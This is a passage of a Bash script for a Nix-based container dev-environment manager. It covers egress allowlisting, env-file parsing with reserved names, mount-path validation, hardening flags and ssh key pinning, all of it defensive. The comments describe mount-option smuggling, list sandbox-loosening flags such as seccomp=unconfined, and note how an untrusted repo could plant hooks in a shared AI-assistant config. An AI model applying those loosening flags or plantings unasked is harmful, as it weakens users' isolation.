deploy_volume()   { printf '%s_%s_deploy' "$CONTAINER_PREFIX" "$1"; }    # e.g. nixenv_myapp_deploy    → /deploy (deploy container only)
project_profile() { printf '/nix/var/nix/profiles/proj-%s' "$1"; }   # per-project extra tooling
# Where the app (code) volume is mounted INSIDE the container. Chosen at init
# time, stored in <project>/app_mount; defaults to /app. Only the runtime
# container and its entrypoint care about this path — the seed/clone/build/sync
# helpers just read/write the volume via a throwaway mount, so the repo lands at
# the volume root regardless and appears at this path when the runtime mounts it.
# Validate a code-volume mount path: absolute, plain characters (it lands in a
# `-v vol:<path>` argument, where a ':' would smuggle in mount options), and not
# colliding with a reserved mount. Shared by `init --app-path` and `import`.
valid_app_mount() {
  case "$1" in
    /*) ;;
    *) warn "the app path must be absolute (got '$1')"; return 1;;
  esac
  case "$1" in
    *[!a-zA-Z0-9._/-]*|*/../*|*/..|*//*) warn "the app path may only contain letters, digits, '._-/' (got '$1')"; return 1;;
  esac
  case "$1" in
    /|/home|/home/*|/databases|/databases/*|/deploy|/deploy/*|/nix|/nix/*|/etc|/etc/*|/tmp|/tmp/*|/proc|/proc/*|/sys|/sys/*|/dev|/dev/*|/root|/root/*|/usr|/usr/*|/bin|/bin/*|/sbin|/sbin/*|/lib|/lib/*|/lib64|/lib64/*|/run|/run/*)
      warn "the app path '$1' collides with a reserved or system path — pick another"; return 1;;
  esac
  return 0
}
project_app_mount() {
  local f; f="$(project_dir "$1")/app_mount"
  if [ -f "$f" ] && [ -s "$f" ]; then cat "$f"; else printf '/app'; fi
}
vol_exists()      { "$ENGINE" volume inspect "$1" >/dev/null 2>&1; }

# ── Egress restriction (ON by default; opt-out per project) ──────────────────
# A restricted project runs on its own --internal network (kernel-enforced: no
# route to the internet), and reaches the outside ONLY through a single shared
# squid (domain allowlist, default-deny, per-project ACLs by source subnet)
# running inside the shared proxy container on port $EGRESS_PORT. Files in
# <project>/:
#   unrestricted   → opt-OUT marker: restriction disabled ('restrict <p> off')
#   allowed_hosts  → validated domains, one per line ('allow' appends; init
#                    seeds the forge domain from the clone URL)
is_restricted()        { [ ! -f "$(project_dir "$1")/unrestricted" ]; }

# Extra engine parameters for a project's container, from the per-project file
#   ~/.nixenv/projects/<project>/extra-parameters
# Deliberately a FILE, not a CLI flag, so it stays project state alongside
# 'unrestricted'/'ports'/'hosts.extra'. Contents are whitespace-separated tokens
# appended VERBATIM to the container's `run` ('#' comments stripped) — a general
# escape hatch for memory limits, devices, ulimits, security-opts, whatever.
#
# Flags are fixed at container CREATION, so edits need a `run <project>`.
project_extra_args() {
  local f; f="$(project_dir "$1")/extra-parameters"
  [ -f "$f" ] || return 0
  sed 's/#.*//' "$f" | tr '\n\t' '  ' | tr -s ' ' | sed 's/^ *//; s/ *$//'
}

# Memory and CPU limits for a project's container, from the per-project file
#   ~/.nixenv/projects/<project>/limits      ('limits <project>' writes it)
# "memory=<size>" (a number with an optional b/k/m/g unit: 512m, 4g) and
# "cpus=<n>" (a decimal: 2, 1.5) lines, '#' comments allowed; the last line for
# a key wins. They become --memory / --cpus on the container's `run`, placed
# BEFORE extra-parameters so a flag there still wins. Values are validated
# here (the file travels in exports) and an invalid one is ignored with a
# warning. Fixed at container CREATION, like every other flag.
LIMIT_KEYS="memory cpus"
valid_limit_memory() {
  case "$1" in
    ''|[!1-9]*|*[!0-9bkmgBKMG]*|*[bkmgBKMG]?*) return 1;;
  esac
  [ "${#1}" -le 12 ]
}
valid_limit_cpus() {
  case "$1" in
    ''|*[!0-9.]*|.*|*.|*.*.*) return 1;;
    *[1-9]*) [ "${#1}" -le 8 ];;
    *) return 1;;   # all zeros
  esac
}
valid_limit() {
  case "$1" in
    memory) valid_limit_memory "$2";;
    cpus)   valid_limit_cpus "$2";;
    *) return 1;;
  esac
}
# The raw value of one key (no validation), empty when unset.
project_limit_raw() {
  local f; f="$(project_dir "$1")/limits"
  [ -f "$f" ] || return 0
  sed 's/#.*//' "$f" | tr -d ' \t\r' | sed -n "s/^$2=//p" | tail -n 1
}
# The validated value of one key; warns (stderr) and prints nothing if invalid.
project_limit() {
  local v; v="$(project_limit_raw "$1" "$2")"
  [ -n "$v" ] || return 0
  if valid_limit "$2" "$v"; then printf '%s\n' "$v"; return 0; fi
  warn "ignoring invalid $2 limit '$v' in $(project_dir "$1")/limits" >&2
}
# Normalised summary, e.g. "memory=4g cpus=2" (empty = no limits). Stored as a
# container label so a running container that predates an edit is detected.
project_limits_summary() {
  local k v out=""
  for k in $LIMIT_KEYS; do
    v="$(project_limit "$1" "$k")"
    if [ -n "$v" ]; then out="${out:+$out }$k=$v"; fi
  done
  printf '%s' "$out"
}
# Engine flags, one per line.
project_limit_args() {
  local k v
  for k in $LIMIT_KEYS; do
    v="$(project_limit "$1" "$k")"
    if [ -n "$v" ]; then printf -- '--%s=%s\n' "$k" "$v"; fi
  done
}
LIMITS_LABEL="nixenv.limits"

# Environment variables for a project, from the host-side file
#   ~/.nixenv/projects/<project>/env
# set in BOTH the project container (login shells, 'shell', 'run <p> cmd',
# hooks, services) and the deploy container. Same syntax as ~/.nixenv/config:
# KEY=VALUE lines, '#' comments, an optional 'export ', blanks around '=', one
# pair of matching quotes. It is PARSED here, never sourced: project_env_write
# turns it into <project>/.env.sh, one `export KEY='value'` line per valid
# entry, quoted by us, which both entrypoints source (mounted read-only at
# /etc/nixenv/env.sh). The dev container can write neither file, so the deploy
# container can trust them (DEP-01).
# Refused names: what nixenv sets itself (PATH, the proxy and CA variables, the
# deploy container's GIT_CONFIG_* hardening, ssh's SSH_*), and every UPPERCASE
# variable the entrypoints use internally — the hooks and services run in the
# entrypoint's own shell, so one of those would change what it does. Names must
# start with a letter, so the entrypoints' `_x` scratch variables are safe too.
PROJECT_ENV_RESERVED="PATH HOME USER LOGNAME SHELL PWD TERM HISTFILE PROFILE ZSH ZSH_CACHE_DIR ZMX_DIR CLAUDE_CODE_PROJECT_DIR_NAME HTTP_PROXY HTTPS_PROXY http_proxy https_proxy NO_PROXY no_proxy SSL_CERT_FILE NIX_SSL_CERT_FILE CURL_CA_BUNDLE REQUESTS_CA_BUNDLE GIT_SSL_CAINFO NODE_EXTRA_CA_CERTS APP_USER APP_MOUNT HOME_DIR SSHD_PORT SSHD SSHKEYGEN SSHRUN RUNSV SVROOT HOSTKEYS SFTP HOOK_STATUS ZSH_BIN CA_BUNDLE"
PROJECT_ENV_RESERVED_PREFIXES="NIXENV_ GIT_CONFIG_ SSH_"
valid_env_name() {
  case "$1" in ''|[!A-Za-z]*|*[!A-Za-z0-9_]*) return 1;; esac
  [ "${#1}" -le 128 ]
}
env_name_reserved() {
  local p
  case " $PROJECT_ENV_RESERVED " in *" $1 "*) return 0;; esac
  for p in $PROJECT_ENV_RESERVED_PREFIXES; do
    case "$1" in "$p"*) return 0;; esac
  done
  return 1
}
# The `export KEY='value'` lines for <project>/env on stdout; warnings on
# stderr name the line and the key, never a value (it is often a secret).
project_env_exports() {
  local f line key val q n=0
  f="$(project_dir "$1")/env"
  [ -f "$f" ] || return 0
  while IFS= read -r line || [ -n "$line" ]; do
    n=$((n + 1))
    line="${line%$'\r'}"                              # CRLF files
    line="${line#"${line%%[![:space:]]*}"}"           # leading blanks
    case "$line" in ""|\#*) continue ;; esac
    case "$line" in "export "*) line="${line#export }"; line="${line#"${line%%[![:space:]]*}"}" ;; esac
    case "$line" in
      *=*) ;;
      *) warn "$f:$n: not KEY=VALUE — ignored" >&2; continue ;;
    esac
    key="${line%%=*}"; key="${key%"${key##*[![:space:]]}"}"
    val="${line#*=}"; val="${val#"${val%%[![:space:]]*}"}"; val="${val%"${val##*[![:space:]]}"}"
    if ! valid_env_name "$key"; then
      warn "$f:$n: '$key' is not a variable name (letters, digits, _; starting with a letter) — ignored" >&2
      continue
    fi
    if env_name_reserved "$key"; then
      warn "$f:$n: $key is set by nixenv — ignored" >&2
      continue
    fi
    case "$val" in
      \"*\"|\'*\') q="${val%"${val#?}"}"; val="${val#"$q"}"; val="${val%"$q"}" ;;
    esac
    # Single quotes: nothing in the value is expanded when it is sourced.
    q="$(printf '%s' "$val" | sed "s/'/'\\\\''/g")"
    printf "export %s='%s'\n" "$key" "$q"
  done < "$f"
}
# Created (comments only, mode 600) when missing, so the file is discoverable.
# Never overwrites an existing one.
write_env_scaffold() {
  local f; f="$(project_dir "$1")/env"
  if [ -e "$f" ] || [ -L "$f" ]; then return 0; fi
  ( umask 077; cat > "$f" <<'EOF'
# nixenv: environment variables for this project (auto-created, empty).
# KEY=VALUE, one per line; '#' comments, an optional 'export ' and one pair of
# quotes are accepted. Parsed by nixenv on the host, never run as a script.
#
# Set in the project container (ssh/shell sessions, hooks, services) AND in the
# deploy container. 'nixenv start <project>' applies an edit: new shells see it
# at once, hooks and services after 'nixenv stop <project> && nixenv start
# <project>'. 'nixenv deploy' reads it at each session.
#
# Meant for secrets: mode 600, and 'export' includes it only with --with-home.
# Names nixenv sets itself (PATH, HOME, NIXENV_*, the proxy variables…) are
# refused with a warning.
#
#   API_URL=https://api.example.com
#   export SENTRY_DSN="https://key@sentry.example.com/1"
EOF
  )
}
# Writes <project>/.env.sh from <project>/env (scaffolding env first). Always
# writes it, empty when there is nothing to set, so the bind mount exists from
# the container's creation and a later edit reaches new shells without a
# restart. Rewritten IN PLACE (`>` keeps the inode the container has mounted).
project_env_write() {
  local pdir out; pdir="$(project_dir "$1")"
  local _mf
  for _mf in env .env.sh; do
    if [ -L "$pdir/$_mf" ]; then
      die "$pdir/$_mf is a symlink — refusing to use it (replace it with a regular file)"
    fi
  done
  write_env_scaffold "$1"
  out="$(project_env_exports "$1")"
  ( umask 077
    {
      echo "# GENERATED by nixenv from the 'env' file next to this one — edit that file."
      if [ -n "$out" ]; then printf '%s\n' "$out"; fi
    } > "$pdir/.env.sh" )
  chmod 600 "$pdir/.env.sh" "$pdir/env" 2>/dev/null || true
}
# Number of variables set by <project>/.env.sh (0 when none).
project_env_count() {
  local n; n="$(grep -c '^export ' "$(project_dir "$1")/.env.sh" 2>/dev/null || true)"
  printf '%s' "${n:-0}"
}

# Defence-in-depth flags for every container nixenv runs long-lived.
# The containers already run as your uid with no usable root, so none of this
# costs a feature:
#   --cap-drop=ALL                 nothing we run needs a capability (low ports
#                                  and ping come from the sysctls instead);
#   no-new-privileges              setuid binaries in debian-slim (mount, passwd,
#                                  chsh…) can't be used to become root;
#   --pids-limit                   a fork bomb in one project can't take down the
#                                  engine VM, and with it every other project.
# NIXENV_PIDS_LIMIT=0 drops the pids limit (e.g. rootless podman without cgroup
# delegation, which rejects it). Memory and CPU are NOT limited by default —
# databases and builds vary too much; set them per project with 'limits'.
container_hardening_args() {
  printf '%s\n' --cap-drop=ALL --security-opt=no-new-privileges
  if [ "${NIXENV_PIDS_LIMIT:-4096}" != 0 ]; then
    printf '%s\n' "--pids-limit=${NIXENV_PIDS_LIMIT:-4096}"
  fi
}

# Created empty (comments only) when missing, so the file is discoverable
# instead of something you have to know about. Never overwrites an existing one.
write_extra_parameters() {
  local f; f="$(project_dir "$1")/extra-parameters"
  [ -f "$f" ] && return 0
  cat > "$f" <<'EOF'
# nixenv: extra parameters for this project's container (auto-created, empty).
# Whitespace-separated flags, appended verbatim to the engine's `run`.
# Applied at container creation — re-run `nixenv start <project>` after editing.
#
# Example — run podman/docker INSIDE the container:
#   --security-opt seccomp=unconfined
#   --security-opt apparmor=unconfined
#   --security-opt label=disable
#   --device /dev/fuse
#   --device /dev/net/tun
# Note: containers start with --cap-drop=ALL, no-new-privileges and a pids limit.
# Flags here come later and win — e.g. --cap-add=SYS_ADMIN or
# --security-opt=no-new-privileges=false — but each one loosens the sandbox.
EOF
}
internal_net()         { printf '%s_%s_egress' "$CONTAINER_PREFIX" "$1"; }
ensure_internal_net()  {
  "$ENGINE" network inspect "$(internal_net "$1")" >/dev/null 2>&1 || \
    "$ENGINE" network create --internal "$(internal_net "$1")" >/dev/null
}
# 'deploy': the throwaway container and its OWN --internal network. '__' (like
# the dev sidecars) so no project's '<prefix>-<name>' can collide, and 'stop'
# with no project sweeps it. Squid gives that network the project's
# allowed_hosts PLUS <project>/deploy_hosts: production goes in the second
# file only, so the dev container still can't reach it.
deploy_container_name() { printf '%s__%s-deploy' "$CONTAINER_PREFIX" "$1"; }
deploy_net()            { printf '%s__%s-deploy' "$CONTAINER_PREFIX" "$1"; }
ensure_deploy_net()     {
  "$ENGINE" network inspect "$(deploy_net "$1")" >/dev/null 2>&1 || \
    "$ENGINE" network create --internal "$(deploy_net "$1")" >/dev/null
}
# The deploy STATE volume (deploy_volume, mounted at /deploy): what must outlive
# a throwaway session — terraform/ansible state, release bookkeeping. Created by
# the first 'deploy', reused after; never mounted in the dev container, so dev
# code can't read or plant what deploy keeps there. Same ownership dance as
# ensure_volumes: a new volume is root-owned, and Docker Desktop resets an EMPTY
# one back to root, hence the .keep.
ensure_deploy_volume() {
  local vol; vol="$(deploy_volume "$1")"
  if ! vol_exists "$vol"; then
    "$ENGINE" volume create "$vol" >/dev/null || return 1
    log "Created deploy state volume '$vol' (→ /deploy)"
  fi
  "$ENGINE" run --rm -u 0 -v "$vol":/deploy \
    -e NIXUID="$(id -u)" -e NIXGID="$(id -g)" \
    "$(img "$RUNTIME_IMAGE")" sh -c '
      [ -z "$(ls -A /deploy 2>/dev/null)" ] && : > /deploy/.keep 2>/dev/null || true
      cur=$(stat -c %u /deploy 2>/dev/null || echo -1)
      [ "$cur" = "$NIXUID" ] || chown -R "$NIXUID:$NIXGID" /deploy
    ' >/dev/null 2>&1 || { warn "deploy volume init/ownership helper failed for '$1'"; return 1; }
}
# Hosts in <project>/deploy_hosts, normalised, one per line (empty if none).
deploy_hosts() {
  local f d; f="$(project_dir "$1")/deploy_hosts"
  [ -f "$f" ] && [ ! -L "$f" ] || return 0
  while IFS= read -r d || [ -n "$d" ]; do
    d="$(printf '%s' "${d%%#*}" | tr -d '[:space:]')"
    [ -n "$d" ] || continue
    if d="$(normalize_allowed_host "$d")"; then printf '%s\n' "$d"; fi
  done < "$f"
}
# What the deploy container may reach: allowed_hosts + deploy_hosts, deduplicated.
deploy_allowlist() {
  local f d; f="$(project_dir "$1")/allowed_hosts"
  {
    if [ -f "$f" ] && [ ! -L "$f" ]; then
      while IFS= read -r d || [ -n "$d" ]; do
        d="$(printf '%s' "${d%%#*}" | tr -d '[:space:]')"
        [ -n "$d" ] || continue
        if d="$(normalize_allowed_host "$d")"; then printf '%s\n' "$d"; fi
      done < "$f"
    fi
    deploy_hosts "$1"
  } | awk '!seen[$0]++'
}

# Subnet of a network (for squid's per-project source ACLs). Docker exposes it
# under .IPAM.Config, podman (netavark) under .Subnets — try both.
net_subnet() {
  local s
  s="$("$ENGINE" network inspect "$1" --format '{{range .IPAM.Config}}{{.Subnet}} {{end}}' 2>/dev/null | awk '{print $1}')"
  [ -n "$s" ] || s="$("$ENGINE" network inspect "$1" --format '{{range .Subnets}}{{.Subnet}} {{end}}' 2>/dev/null | awk '{print $1}')"
  printf '%s' "$s"
}

# ── Templates ────────────────────────────────────────────────────────────────
# A template is ONE file which becomes the project's flake.nix. It may carry
# metadata in leading comments, which nixenv reads BEFORE building:
#   # nixenv:description  WordPress + PHP + MariaDB
#   # nixenv:allow        wordpress.org api.wordpress.org
#   # nixenv:port         8080
#   # nixenv:app-path     /var/www/html
# Everything else (packages, services, first-run setup) is plain Nix + the
# startup hook, so templates need no support code here.

# Resolve a template ref to a local file, fetching + caching if remote.
# Prints the path; returns 1 on failure.
resolve_template() {
  local ref="$1" url="" dest=""
  # An existing file always wins — absolute, ./relative or bare relative
  # (templates/foo.nix). Checked BEFORE the short-name branch so a path that
  # exists is never mistaken for a name.
  if [ -f "$ref" ]; then printf '%s' "$ref"; return 0; fi
  case "$ref" in
    https://*|file://*) url="$ref" ;;
    http://*)
      # A template is code (its flake is built, its hook runs): anyone on the
      # path could swap it over plain HTTP.
      if [ "${NIXENV_ALLOW_INSECURE_TEMPLATES:-0}" = 1 ]; then url="$ref"
      else warn "refusing a template over plain http:// — use https:// (or NIXENV_ALLOW_INSECURE_TEMPLATES=1)"; return 1
      fi ;;
    *://*) warn "unsupported template URL scheme: $ref"; return 1 ;;
    /*|./*|../*|*/*)                                # looks like a path, but isn't
      warn "no such template file: $ref"; return 1 ;;
    *.nix)                                          # a filename that doesn't exist
      warn "no such template file: $ref (short names have no .nix suffix)"; return 1 ;;
    *)
      case "$ref" in *[!a-zA-Z0-9._-]*) warn "invalid template name: $ref"; return 1;; esac
      url="$TEMPLATE_BASE/${ref}.nix"
      case "$url" in
        http://*)
          if [ "${NIXENV_ALLOW_INSECURE_TEMPLATES:-0}" != 1 ]; then
            warn "TEMPLATE_BASE is plain http:// — refusing (use https://, or NIXENV_ALLOW_INSECURE_TEMPLATES=1)"; return 1
          fi ;;
      esac ;;
  esac

  # file:// (a clone's or Homebrew's own templates): read directly, no curl —
  # a local path may contain spaces, which curl rejects in a URL.
  case "$url" in
    file://*)
      dest="${url#file://}"
      [ -f "$dest" ] || { warn "no such template: $dest"; return 1; }
      log "Using template: $dest" >&2
      printf '%s' "$dest"; return 0 ;;
  esac

  mkdir -p "$TEMPLATE_CACHE"
  dest="$TEMPLATE_CACHE/$(printf '%s' "$url" | tr -c 'a-zA-Z0-9._-' '_')"
  have curl || { warn "curl is required to fetch templates"; return 1; }
  log "Fetching template: $url" >&2
  curl -fsSL --max-time 30 -o "$dest.tmp" "$url" || { warn "could not fetch $url"; return 1; }
  [ -s "$dest.tmp" ] || { warn "template is empty: $url"; rm -f "$dest.tmp"; return 1; }
  mv "$dest.tmp" "$dest"
  # Show exactly what was fetched, so it can be compared/pinned.
  local sum=""
  if have sha256sum; then sum="$(sha256sum "$dest" | cut -d' ' -f1)"
  elif have shasum; then sum="$(shasum -a 256 "$dest" | cut -d' ' -f1)"; fi
  [ -z "$sum" ] || log "template sha256: $sum" >&2
  printf '%s' "$dest"
}

# Read one metadata key from a template file: template_meta <file> <key>
template_meta() {
  sed -n "s/^[[:space:]]*#[[:space:]]*nixenv:$2[[:space:]]\{1,\}//p" "$1" | head -1
}

# Extract the forge hostname from a git clone URL (https/ssh/scp-like forms).
forge_host_from_url() {
  local url="$1" host=""
  case "$url" in
    http://*|https://*|ssh://*|git://*)
      host="${url#*://}"; host="${host%%/*}"; host="${host##*@}"; host="${host%%:*}";;
    *@*:*)   # scp-like: git@host:path
      host="${url#*@}"; host="${host%%:*}";;
  esac
  printf '%s' "$host"
}

# Normalise + validate one allowlist entry. '*.foo' → '.foo' (squid's
# subdomain form); a bare name stays EXACT. Rejects schemes, ports and paths.
# Prints the normalised value; returns 1 if invalid.
normalize_allowed_host() {
  local d; d="$(printf '%s' "$1" | tr -d '[:space:]')"
  [ -n "$d" ] || return 1
  case "$d" in \*.*) d=".${d#\*.}";; esac
  case "$d" in *[!a-zA-Z0-9.-]*) return 1;; esac
  printf '%s' "$d"
}

# Append a domain to <project>/allowed_hosts (deduplicated).
add_allowed_host() {
  local pdir domain="$2" f; pdir="$(project_dir "$1")"; f="$pdir/allowed_hosts"
  [ -n "$domain" ] || return 0
  mkdir -p "$pdir"; touch "$f"
  grep -qxF "$domain" "$f" 2>/dev/null || { printf '%s\n' "$domain" >> "$f"; ok "allowed host: $domain"; }
}

# Ensure the project's /app and /home volumes exist and are OWNED BY OUR UID, so
# the non-root runtime container can write them. Named volumes start root-owned;
# we create them and chown via a one-time throwaway root helper container (only
# the running container is non-root). A freshly-created home volume is seeded
# from the host seed dir (<project>/home: skeleton + git identity/credentials).
ensure_volumes() {
  local name="$1" uid gid pdir appv homev dbv
  uid="$(id -u)"; gid="$(id -g)"; pdir="$(project_dir "$name")"
  appv="$(app_volume "$name")"; homev="$(home_volume "$name")"; dbv="$(db_volume "$name")"

  # Create any missing volume (existing ones are left as-is, with their data).
  vol_exists "$appv"  || "$ENGINE" volume create "$appv"  >/dev/null
  vol_exists "$homev" || "$ENGINE" volume create "$homev" >/dev/null
  vol_exists "$dbv"   || "$ENGINE" volume create "$dbv"   >/dev/null

  # Array (not a word-split string) so a $HOME with spaces survives quoting.
  local seedmount; seedmount=()
  [ -d "$pdir/home" ] && seedmount=(-v "$pdir/home:/seed:ro")

  # One ROOT helper: (1) seed the home volume ONLY if it's empty (never clobbers
  # existing data); (2) fix ownership of any volume whose root isn't our uid —
  # this self-heals volumes left root-owned by an interrupted run. The `chown -R`
  # fires ONLY when the owner is wrong, so a populated, correctly-owned volume
  # (e.g. /databases) is read but never modified.
  "$ENGINE" rm -f "${CONTAINER_PREFIX}__initvol-$name" >/dev/null 2>&1 || true
  "$ENGINE" run --rm --name "${CONTAINER_PREFIX}__initvol-$name" -u 0 \
    -v "$appv":/app -v "$homev":/home -v "$dbv":/databases \
    ${seedmount[@]+"${seedmount[@]}"} \
    -e NIXUID="$uid" -e NIXGID="$gid" \
    "$(img "$RUNTIME_IMAGE")" sh -c '
      if [ -d /seed ] && [ -z "$(ls -A /home 2>/dev/null)" ]; then
        cp -a /seed/. /home/ 2>/dev/null || cp -R /seed/. /home/ 2>/dev/null || true
      fi
      # Docker Desktop resets an EMPTY named volume back to root on the next
      # mount, wiping our chown. Drop a .keep so the volume is non-empty and its
      # ownership sticks. (clone_repo removes /app/.keep before cloning.)
      [ -z "$(ls -A /app 2>/dev/null)" ]       && : > /app/.keep       2>/dev/null || true
      [ -z "$(ls -A /databases 2>/dev/null)" ] && : > /databases/.keep 2>/dev/null || true
      for d in /app /home /databases; do
        cur=$(stat -c %u "$d" 2>/dev/null || echo -1)
        [ "$cur" = "$NIXUID" ] || chown -R "$NIXUID:$NIXGID" "$d"
      done
    ' >/dev/null 2>&1 || warn "volume init/ownership helper failed for '$name'"
}

# Generate the /etc/passwd, /etc/group, /etc/shadow that the container runs with.
# The container runs as the host uid/gid; these files give that id the name
# 'app' (home /home/app, shell = shared zsh). Both accounts have NO usable
# password ('*'): login is by the per-project ssh key only. OpenSSH
# treats '*' as "no password", not "locked" (locked is a '!' prefix), so pubkey
# auth still works. They are bind-mounted read-only into the container.
write_passwd_files() {
  local pdir="$1" uid gid sh="$PROFILE/bin/zsh"
  uid="$(id -u)"; gid="$(id -g)"
  cat > "$pdir/passwd" <<EOF
root:x:0:0:root:/root:/bin/sh
$APP_USER:x:$uid:$gid:$APP_USER:/home/$APP_USER:$sh
EOF
  cat > "$pdir/group" <<EOF
root:x:0:
$APP_USER:x:$gid:
EOF
  cat > "$pdir/shadow" <<EOF
root:*:19000:0:99999:7:::
$APP_USER:*:19000:0:99999:7:::
EOF
  chmod 644 "$pdir/passwd" "$pdir/group" "$pdir/shadow"
}
container_name() { printf '%s-%s' "$CONTAINER_PREFIX" "$1"; }
container_exists()  { "$ENGINE" ps -a --format '{{.Names}}' | grep -qx "$1"; }
container_running() { "$ENGINE" ps    --format '{{.Names}}' | grep -qx "$1"; }

# Write a host-side ssh client config at <project>/ssh/config (once — never
# clobbers your edits), so `ssh <project>` connects to the container. Your
# ~/.ssh/config picks it up via `Include ~/.nixenv/projects/*/ssh/config`
# (run: nixenv ssh-config --install).
# Per-project ssh key: the ONLY credential the container's sshd accepts.
# Generated on the HOST and kept in <project>/ssh/, which never travels in an
# export — so another project, or someone handed an archive, has no copy.
#
# <project>/ssh/authorized_keys is what gets bind-mounted read-only into the
# container: the project key, plus any lines YOU put in
# <project>/ssh/authorized_keys.extra (e.g. your own key for VS Code). Rewritten
# IN PLACE on every run, so the running container's bind mount sees updates.
# Generate an ed25519 keypair on the HOST (host ssh-keygen, else the store's).
gen_ed25519() {
  local key="$1" comment="$2" dir; dir="$(dirname "$key")"
  if have ssh-keygen; then
    ssh-keygen -q -t ed25519 -N '' -C "$comment" -f "$key" </dev/null \
      || die "could not generate $key"
  else
    # No host ssh-keygen: use the store's (openssh is in the base flake).
    "$ENGINE" run --rm --user "$(id -u):$(id -g)" $(engine_userns) \
      -v "$NIX_VOLUME":/nix:ro -v "$dir":/out "$(img "$RUNTIME_IMAGE")" \
      "$PROFILE/bin/ssh-keygen" -q -t ed25519 -N '' -C "$comment" -f "/out/$(basename "$key")" \
      || die "could not generate $key (and no ssh-keygen on the host)"
  fi
  chmod 600 "$key"
}

ensure_project_ssh_key() {
  local pdir="$1" sd key hkey name
  sd="$pdir/ssh"; key="$sd/id_ed25519"; hkey="$sd/host_ed25519_key"; name="$(basename "$pdir")"
  mkdir -p "$sd"; chmod 700 "$sd"
  if [ ! -f "$key" ]; then
    gen_ed25519 "$key" "nixenv-$name"
    ok "generated the project ssh key: $key"
  fi
  # The container's HOST key is generated here too and mounted
  # read-only, so its fingerprint is known BEFORE the first connection. `ssh
  # <project>` then checks it strictly — a process squatting the project's port
  # after the container stops can't impersonate it.
  if [ ! -f "$hkey" ]; then
    gen_ed25519 "$hkey" "nixenv-$name-host"
  fi
  printf '%s %s\n' "$(ssh_host_alias "$name")" "$(cut -d' ' -f1,2 "$hkey.pub")" > "$sd/known_hosts"
  chmod 644 "$sd/known_hosts"
  # (if/fi, not `[ -f ] && …`: inside a { } group a false test would make the
  # whole group fail and skip writing the file.)
  {
    cat "$key.pub"
    if [ -f "$sd/authorized_keys.extra" ]; then
      grep -v '^[[:space:]]*#' "$sd/authorized_keys.extra" | grep -v '^[[:space:]]*$' || true
    fi
    if [ -f "$SSH_REMOTE_FILE" ]; then host_login_keys; fi
  } > "$sd/authorized_keys"
  chmod 644 "$sd/authorized_keys"
}

# With 'ssh-config --remote' on (SSH-04): the keys that may log in to THIS host
# as you, which can already 'nixenv shell' any project, so a project accepting
# them grants nothing new. Plain key lines only: a key restricted on the host
# (command=, from=, restrict…) must not become a full shell in a project.
host_login_keys() {
  [ -f "$HOST_AUTHORIZED_KEYS" ] && [ ! -L "$HOST_AUTHORIZED_KEYS" ] || return 0
  grep -E '^(ssh-(ed25519|rsa)|ecdsa-sha2-nistp(256|384|521)|sk-(ssh-ed25519|ecdsa-sha2-nistp256)@openssh\.com) [A-Za-z0-9+/]+={0,3}( [^[:cntrl:]]*)?$' \
    "$HOST_AUTHORIZED_KEYS" || true
}

# The name a project's host key is recorded under — independent of the port.
ssh_host_alias() { printf 'nixenv-%s' "$1"; }

write_host_ssh_config() {
  local name="$1" port pdir sd
  port="$(project_port "$name")"
  pdir="$(project_dir "$name")"; sd="$pdir/ssh"
  mkdir -p "$sd"
  if [ -f "$sd/config" ]; then
    # Written before key auth: add the IdentityFile lines after 'User',
    # leaving any hand edits alone. Without them `ssh <project>` would offer the
    # wrong keys and be refused.
    if ! grep -q 'IdentityFile' "$sd/config"; then
      awk -v k="$sd/id_ed25519" '
        { print }
        /^[[:space:]]*User[[:space:]]/ && !done {
          print "    IdentityFile \"" k "\""; print "    IdentitiesOnly yes"; done=1 }
      ' "$sd/config" > "$sd/config.tmp" && mv "$sd/config.tmp" "$sd/config"
      ok "added the project key to $sd/config"
    fi
    # Written before host-key pinning: swap the two generated
    # "trust anything" lines for the pinned ones; other hand edits are kept.
    if grep -qE '^[[:space:]]*(StrictHostKeyChecking[[:space:]]+no|UserKnownHostsFile[[:space:]]+/dev/null)' "$sd/config"; then
      awk -v kh="$sd/known_hosts" -v alias="$(ssh_host_alias "$name")" '
        /^[[:space:]]*StrictHostKeyChecking[[:space:]]+no[[:space:]]*$/ {
          print "    StrictHostKeyChecking yes"; print "    HostKeyAlias " alias; next }
        /^[[:space:]]*UserKnownHostsFile[[:space:]]+\/dev\/null[[:space:]]*$/ {
          print "    UserKnownHostsFile \"" kh "\""; next }
        { print }
      ' "$sd/config" > "$sd/config.tmp" && mv "$sd/config.tmp" "$sd/config"
      ok "pinned the project host key in $sd/config"
    fi
    # The zmx session name must come from %n (the host exactly as typed:
    # "myapp", "myapp.tests"). %k is the HOST KEY ALIAS when one is set, so
    # after host-key pinning added HostKeyAlias, every `ssh myapp.<x>` attached
    # to the same session "nixenv-myapp". Fix configs written with %k.
    if grep -qE '^[[:space:]]*RemoteCommand[[:space:]].*zmx attach %k[[:space:]]*$' "$sd/config"; then
      sed 's/\(zmx attach \)%k[[:space:]]*$/\1%n/' "$sd/config" > "$sd/config.tmp" \
        && mv "$sd/config.tmp" "$sd/config"
      ok "fixed the zmx session name in $sd/config (%k → %n)"
    fi
    return 0
  fi
  # ssh takes the FIRST value it finds for each option: the shared block sets
  # no RemoteCommand, so the bare '<p>' is a plain shell and only '<p>.<x>'
  # picks up zmx from the second block. Exact names, never '<p>*', which would
  # also match another project such as '<p>-api' and connect it here.
  cat > "$sd/config" <<EOF
# nixenv: ssh config for project '$name' (auto-created when missing — edit freely).
#   ssh $name          → a plain shell (no zmx); ssh $name <cmd> runs a command
#   ssh $name.<x>      → attaches a persistent zmx session named '$name.<x>'
# zmx (github:neurosnap/zmx) gives re-attachable terminal sessions over ssh.
Host $name $name.*
    HostName 127.0.0.1
    Port $port
    User $APP_USER
    IdentityFile "$sd/id_ed25519"
    IdentitiesOnly yes
    StrictHostKeyChecking yes
    HostKeyAlias $(ssh_host_alias "$name")
    UserKnownHostsFile "$sd/known_hosts"
    LogLevel ERROR
    ControlMaster auto
    ControlPath ~/.ssh/cm-%r@%h:%p
    ControlPersist 10m

Host $name.*
    RequestTTY yes
    RemoteCommand $PROFILE/bin/zmx attach %n
EOF
  ok "wrote host ssh config: $sd/config"
}

# Claude state is PER PROJECT; only the login is shared.
# Sharing ~/.claude and ~/.claude.json read-write let any project — e.g. an
# untrusted repo's startup hook — plant an MCP server, a settings.json hook, a
# CLAUDE.md or a slash command that then ran in EVERY other project. Now:
#   ~/.nixenv/claude/profiles/<p>/dot-claude  → /home/app/.claude       (settings, hooks, commands…)
#   ~/.nixenv/claude/profiles/<p>/claude.json → /home/app/.claude.json  (MCP servers, prefs)
